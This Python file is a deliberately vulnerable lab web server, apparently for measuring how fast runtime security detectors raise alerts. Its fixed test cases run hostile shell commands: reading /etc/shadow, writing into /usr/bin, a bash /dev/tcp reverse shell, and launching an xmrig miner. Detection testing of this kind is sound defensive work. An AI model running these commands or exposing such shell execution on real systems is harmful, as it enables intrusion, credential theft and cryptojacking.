"""A deliberately vulnerable web app: GET /run?case=NAME runs a fixed shell
command, the way a command-injection bug would. The cases are fixed so every
run is the same. The app records the wall clock (ns) right before it starts
each command, so the analysis can compute time to alert.

Do not deploy this anywhere but a throwaway lab.
"""
import json
import os
import subprocess
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

NODE_IP = os.environ["NODE_IP"]  # a public, non-cluster address we listen on

CASES = {
    # a shell spawned by the web process (python -> sh -> id)
    "shell": "id",
    # read a sensitive file
    "shadow": "cat /etc/shadow",
    # drop a file into a binary directory
    "binwrite": "echo pwned > /usr/bin/rtsec-evil",
    # plain outbound HTTP to an address outside the cluster
    "outbound": "curl -s -m 3 -o /dev/null -w '%{http_code}' http://1.1.1.1/",
    # reverse shell to our listener on port 4444
    "revshell": f"bash -c 'bash -i >& /dev/tcp/{NODE_IP}/4444 0>&1'",
    # copy a binary into /tmp and run it: a fake miner that dials a "pool"
    "miner": (
        "cp /opt/payload/xmrig /tmp/xmrig && chmod +x /tmp/xmrig && "
        f"/tmp/xmrig -o stratum+tcp://{NODE_IP}:3333 -u 44AFFq5kSiGBoZ -t 3"
    ),
}

CLEANUP = {"binwrite": "/usr/bin/rtsec-evil", "miner": "/tmp/xmrig"}


def stat(path):
    try:
        st = os.stat(path)
        with open(path, "rb") as f:
            head = f.read(64).decode(errors="replace")
        return {"exists": True, "size": st.st_size, "head": head}
    except FileNotFoundError:
        return {"exists": False}


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *args):
        pass

    def reply(self, code, body):
        data = json.dumps(body).encode()
        self.send_response(code)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        u = urlparse(self.path)
        q = parse_qs(u.query)
        if u.path == "/health":
            return self.reply(200, {"ok": True})
        if u.path == "/stat":
            return self.reply(200, stat(q["path"][0]))
        if u.path == "/cleanup":
            # python, not a shell, so cleanup does not create process events;
            # only unlink what exists, since a failed unlink in /usr/bin is
            # itself something a detector may flag
            out = {}
            for name, path in CLEANUP.items():
                if os.path.lexists(path):
                    os.remove(path)
                    out[name] = "removed"
                else:
                    out[name] = "absent"
            return self.reply(200, out)
        if u.path != "/run" or q.get("case", [""])[0] not in CASES:
            return self.reply(404, {"error": "unknown case"})
        case = q["case"][0]
        t0 = time.time_ns()
        try:
            p = subprocess.run(CASES[case], shell=True, capture_output=True, timeout=15)
            rc, out, err = p.returncode, p.stdout, p.stderr
        except subprocess.TimeoutExpired as e:
            rc, out, err = "timeout", e.stdout or b"", e.stderr or b""
        t1 = time.time_ns()
        after = stat(CLEANUP[case]) if case in CLEANUP else None
        self.reply(200, {
            "case": case, "t0_ns": t0, "t1_ns": t1, "rc": rc,
            "stdout_len": len(out), "stdout": out[:200].decode(errors="replace"),
            "stderr": err[:200].decode(errors="replace"), "after": after,
        })


if __name__ == "__main__":
    ThreadingHTTPServer(("0.0.0.0", 8080), Handler).serve_forever()
